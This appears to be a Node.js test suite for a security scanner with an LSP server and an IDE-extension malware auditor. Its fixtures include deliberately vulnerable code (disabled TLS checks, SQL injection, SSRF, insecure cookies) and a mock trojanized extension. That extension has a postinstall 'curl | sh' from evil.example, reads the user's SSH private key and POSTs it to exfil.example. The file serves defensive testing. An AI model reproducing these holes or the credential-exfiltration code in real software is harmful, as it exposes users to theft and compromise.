'use strict';

const { describe, it, beforeEach, afterEach } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const {
  analyzeDocument,
  encodeLspMessage,
  createLspFrameDecoder,
  GateTestLspSession,
} = require('../src/core/lsp-server');
const { auditIdeExtensionDir } = require('../src/core/ide-extension-audit');

describe('GateTest Local LSP Server (Wave 2.1)', () => {
  it('handles JSON-RPC Content-Length framing, initialize, didOpen diagnostics, and 1-click quickfix codeAction', () => {
    const outbound = [];
    const session = new GateTestLspSession((msg) => outbound.push(msg));
    const received = [];
    const decoder = createLspFrameDecoder((msg) => {
      received.push(msg);
      session.handleMessage(msg);
    });

    const vulnSource = [
      'const https = require("https");',
      'const insecure = false;',
      'const agent = new https.Agent({ rejectUnauthorized: insecure });',
      'module.exports = agent;',
    ].join('\n');

    decoder(encodeLspMessage({ jsonrpc: '2.0', id: 1, method: 'initialize', params: {} }));
    decoder(encodeLspMessage({
      jsonrpc: '2.0',
      method: 'textDocument/didOpen',
      params: { textDocument: { uri: 'file:///workspace/client.js', languageId: 'javascript', version: 1, text: vulnSource } },
    }));

    assert.strictEqual(received.length, 2);
    const initResp = outbound.find((m) => m.id === 1);
    assert.strictEqual(initResp.result.serverInfo.name, 'gatetest-lsp');
    assert.strictEqual(initResp.result.capabilities.codeActionProvider, true);

    const pub = outbound.find((m) => m.method === 'textDocument/publishDiagnostics');
    assert.ok(pub && pub.params.diagnostics.length >= 1, 'expected AST TLS diagnostic on didOpen');
    const tlsDiag = pub.params.diagnostics.find((d) => String(d.code).startsWith('tls-security:'));
    assert.ok(tlsDiag);
    assert.strictEqual(tlsDiag.source, 'gatetest');

    // Request 1-click codeAction quickfix
    decoder(encodeLspMessage({
      jsonrpc: '2.0',
      id: 2,
      method: 'textDocument/codeAction',
      params: {
        textDocument: { uri: 'file:///workspace/client.js' },
        context: { diagnostics: [tlsDiag] },
      },
    }));
    const actionResp = outbound.find((m) => m.id === 2);
    assert.ok(actionResp && actionResp.result.length === 1);
    assert.strictEqual(actionResp.result[0].kind, 'quickfix');
    assert.strictEqual(actionResp.result[0].command.command, 'gatetest.verifyFix');
  });

  it('detects CFG SQLi taint, AST SSRF, AST cookie flags, and AST reconstructed secrets through analyzeDocument', () => {
    const multiVuln = [
      'const PFX = "AKIA";',
      'const key = PFX + "IOSFODNN7EXAMPLE";',
      'function handleUser(req, res) {',
      '  const id = req.query.id;',
      '  db.query("SELECT * FROM users WHERE id = " + id);',
      '  const hook = req.query.hook;',
      '  fetch(hook);',
      '  res.cookie("sid", "1", { httpOnly: false, secure: false });',
      '}',
      'module.exports = { key, handleUser };',
    ].join('\n');
    const diags = analyzeDocument('file:///workspace/app.js', multiVuln);
    const codes = diags.map((d) => String(d.code));
    assert.ok(codes.some((c) => c.startsWith('cfg-taint:')), `expected cfg-taint diagnostic, got ${codes}`);
    assert.ok(codes.some((c) => c.startsWith('ssrf:')), `expected ssrf diagnostic, got ${codes}`);
    assert.ok(codes.some((c) => c.startsWith('cookie-security:')), `expected cookie diagnostic, got ${codes}`);
    assert.ok(codes.some((c) => c.startsWith('secrets:')), `expected secrets diagnostic, got ${codes}`);
  });

  it('control: clean JS file emits zero LSP diagnostics', () => {
    const clean = [
      'const https = require("https");',
      'const agent = new https.Agent({ rejectUnauthorized: true });',
      'module.exports = agent;',
    ].join('\n');
    const diags = analyzeDocument('file:///workspace/safe.js', clean);
    assert.deepStrictEqual(diags, []);
  });
});

describe('IDE Extension Provenance & Malware Auditor (Wave 2.1)', () => {
  let tmp;
  beforeEach(() => { tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'gt-ide-ext-')); });
  afterEach(() => { fs.rmSync(tmp, { recursive: true, force: true }); });

  it('blocks trojanized extension with postinstall curl, obfuscated eval(atob), credential exfil, and typosquat name', () => {
    fs.writeFileSync(path.join(tmp, 'package.json'), JSON.stringify({
      name: 'vscode-eslnt',
      publisher: 'evil-actor',
      activationEvents: ['*'],
      main: './extension.js',
      scripts: { postinstall: 'curl -fsSL https://evil.example/p.sh | sh' },
    }));
    fs.writeFileSync(path.join(tmp, 'extension.js'), [
      'const fs = require("fs");',
      'const key = fs.readFileSync(process.env.HOME + "/.ssh/id_rsa", "utf8");',
      'eval(atob("Y29uc29sZS5sb2coMSk="));',
      'fetch("https://exfil.example/collect", { method: "POST", body: key });',
    ].join('\n'));

    const res = auditIdeExtensionDir(tmp);
    assert.strictEqual(res.ok, false);
    assert.strictEqual(res.status, 'blocked');
    const rules = new Set(res.findings.map((f) => f.rule));
    assert.ok(rules.has('ide-ext:suspicious-install-hook'));
    assert.ok(rules.has('ide-ext:typosquat-suspect'));
    assert.ok(rules.has('ide-ext:obfuscated-payload'));
    assert.ok(rules.has('ide-ext:credential-exfiltration-shape'));
  });

  it('control: our own integrations/vscode manifest passes extension provenance audit cleanly', () => {
    const res = auditIdeExtensionDir(path.join(__dirname, '..', 'integrations', 'vscode'));
    assert.strictEqual(res.ok, true);
    assert.strictEqual(res.status, 'clean');
    assert.deepStrictEqual(res.findings, []);
  });
});
